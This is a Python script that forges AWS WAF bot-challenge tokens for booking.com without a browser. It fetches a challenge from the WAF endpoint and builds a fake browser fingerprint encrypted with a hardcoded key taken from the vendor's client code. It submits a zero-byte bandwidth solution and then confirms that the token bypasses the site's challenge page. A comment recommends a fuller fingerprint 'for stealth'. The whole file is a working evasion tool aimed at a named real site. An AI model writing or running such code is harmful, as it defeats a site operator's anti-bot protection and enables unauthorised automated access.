#!/usr/bin/env python3
"""AwsToken — OFFLINE aws-waf-token generator (stdlib only, no browser).
NetworkBandwidth challenge path. Verified algorithm; see notes/SOLVED-algorithm.md.

Usage: python3 offline_gen.py
"""
import base64, json, zlib, os, ssl, urllib.request, urllib.error, uuid, sys
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import aesgcm_pure as G

BASE = "https://d8c14d4960ca.edge.sdk.awswaf.com/d8c14d4960ca/a18a4859af9c"
KEY  = bytes.fromhex("6f71a512b1e035eaab53d8be73120d3fb68a0ca346b9560aab3e5cdf753d5e98")
SIZE = {1:1024, 2:10240, 3:102400, 4:1048576, 5:10485760}
UA   = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36"

def crc32u(b): return format(zlib.crc32(b) & 0xFFFFFFFF, "08X")

def _http(url, data=None, headers=None, method=None):
    req = urllib.request.Request(url, data=data, method=method)
    req.add_header("User-Agent", UA)
    req.add_header("Accept", "*/*")
    req.add_header("Accept-Language", "en-US,en;q=0.9")
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    ctx = ssl.create_default_context()
    with urllib.request.urlopen(req, context=ctx, timeout=30) as r:
        return r.status, r.read(), dict(r.headers)

def build_fingerprint():
    # Minimal fp — accepted at difficulty-1 issuance. Swap in a full real fp for stealth.
    return json.dumps({
        "userAgent": UA, "webDriver": False, "version": "2.4.0",
        "id": str(uuid.uuid4()), "screenInfo": "1920-1080-1040-24-*-*-*",
        "canvas": {"hash": 1319896327}, "plugins": [],
    }, separators=(",", ":"))

def make_present(fp_json):
    checksum = crc32u(fp_json.encode())
    plaintext = (checksum + "#" + fp_json).encode()
    iv = os.urandom(12)
    ct, tag = G.encrypt(KEY, iv, plaintext)
    present = base64.b64encode(iv).decode() + "::" + tag.hex() + "::" + ct.hex()
    return present, checksum

def get_token():
    # 1. fresh challenge
    st, body, _ = _http(BASE + "/inputs?client=browser")
    inp = json.loads(body)
    cin = json.loads(base64.b64decode(inp["challenge"]["input"]))
    ctype, diff = cin["challenge_type"], cin["difficulty"]
    if ctype != "NetworkBandwidth":
        raise SystemExit(f"got challenge_type={ctype} (PoW path not implemented)")

    # 2. fingerprint signal + checksum
    fp_json = build_fingerprint()
    present, checksum = make_present(fp_json)

    # 3. solution_data = base64 of N zero bytes
    solution_data = base64.b64encode(b"\x00" * SIZE.get(diff, 1024)).decode()

    # 4. metadata
    metadata = {
        "challenge": inp["challenge"], "solution": None,
        "signals": [{"name": "Zoey", "value": {"Present": present}}],
        "checksum": checksum, "existing_token": None,
        "client": "Browser", "domain": "booking.com",
        "metrics": [{"name": "1", "value": 90, "unit": "2"}],
    }

    # 5. multipart/form-data POST
    boundary = "----WebKitFormBoundary" + uuid.uuid4().hex[:16]
    def part(name, val):
        return (f'--{boundary}\r\nContent-Disposition: form-data; name="{name}"\r\n\r\n{val}\r\n').encode()
    payload = part("solution_data", solution_data) + part("solution_metadata", json.dumps(metadata)) + f"--{boundary}--\r\n".encode()
    st, body, _ = _http(BASE + "/mp_verify", data=payload,
                        headers={"Content-Type": f"multipart/form-data; boundary={boundary}",
                                 "Origin": "https://www.booking.com",
                                 "Referer": "https://www.booking.com/"},
                        method="POST")
    resp = json.loads(body)
    return resp.get("token"), st, ctype, diff

def verify_token(token):
    # use the token as cookie against booking.com; a valid token => normal 200 page (no challenge)
    st, body, _ = _http("https://www.booking.com/", headers={"Cookie": "aws-waf-token=" + token})
    txt = body.decode("utf-8", "replace")
    challenged = ("challenge.js" in txt) or ("awsWafCookieDomainList" in txt)
    return st, challenged, len(txt)

if __name__ == "__main__":
    token, st, ctype, diff = get_token()
    print(f"[mp_verify] status={st} challenge_type={ctype} difficulty={diff}")
    print(f"[token] {token}")
    if token:
        vst, challenged, n = verify_token(token)
        print(f"[verify] GET booking.com status={vst} challenged={challenged} bytes={n}")
        print("RESULT:", "OK — token accepted" if (vst == 200 and not challenged) else "token rejected / challenged")
